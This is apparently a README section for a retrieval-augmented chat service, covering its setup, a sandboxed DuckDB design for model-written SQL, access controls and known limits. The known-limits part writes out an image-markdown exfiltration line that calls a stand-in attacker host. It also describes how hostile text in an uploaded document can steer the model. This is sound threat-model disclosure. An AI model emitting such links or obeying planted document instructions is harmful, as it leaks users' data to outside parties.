## Run

Start the services (Qdrant, Postgres, Redis, Keycloak), then the API and the ingestion worker, each in its own terminal:

```bash
make up
make api
make worker
```

`make` lists all targets (`test`, `lint`, `down` too).

Swagger UI: http://localhost:8011/docs. Keycloak setup: [docs/keycloak.md](docs/keycloak.md).

## Design decisions

- **Spreadsheet questions use DuckDB, not Postgres.** Each cleaned sheet is a CSV (6 sheets, a few MB). For each question the agent loads the sheets it found into a throwaway in-memory DuckDB (`read_csv`, no import step) and runs one model-written SELECT there. The copy is discarded afterwards, so the model's SQL never touches Postgres, which holds the document registry, chat history and audit log. It runs with a 1 GB memory limit, 2 threads, a 10 s timeout and file access off. Postgres would put model-written SQL next to that data and would need its own read-only role and group filtering. Revisit if sheets grow so large that loading them per question is slow, or if users must edit rows.
- **No answer cache.** A cached answer to a similar question can cite a document that has since been replaced, and a close question can have a different correct answer.

## Security

- Login is Keycloak (OIDC, PKCE). Each search and each table lookup is filtered by the caller's groups; the filter is applied in the tool code from the verified token, not by the model.
- Upload and delete need the `rag-admin` role. Uploads and deletes are written to an audit log.
- Limits: message 2000 characters, upload 50 MB, 30 requests per minute per user, model-written SQL capped at 1 GB RAM, 2 threads and 10 s.
- Model-written SQL: one SELECT/WITH only, run on a throwaway in-memory copy with file access off. A regex guard rejects anything else, and the sandbox contains what the regex misses.
- Services listen on localhost only; secrets live in a gitignored `.env`.

### Known limits

- **Image markdown exfiltration:** the model can write `![x](http://attacker/?q=...)` if a document tells it to. The UI never loads remote images; the API output is not safe to render elsewhere without the same rule.
- **Hostile text in an uploaded document:** only admins upload, but a poisoned document can still steer answers about itself. There is no input filter or guard model: it is bypassable and adds latency.
- **Wrong answers:** every cited quote is checked against the source text, so an invented quote is rejected. A real quote used to support a wrong conclusion is not caught.
- **"List all documents":** chat answers from similarity search over chunks, so a list would look complete and not be. Use the documents panel.

### Local deployment

Embeddings and the reranker run locally (`bge-small-en-v1.5`, `bge-reranker-base`), on CPU or GPU. All LLM calls go to OpenRouter, so no GPU is needed for the models.
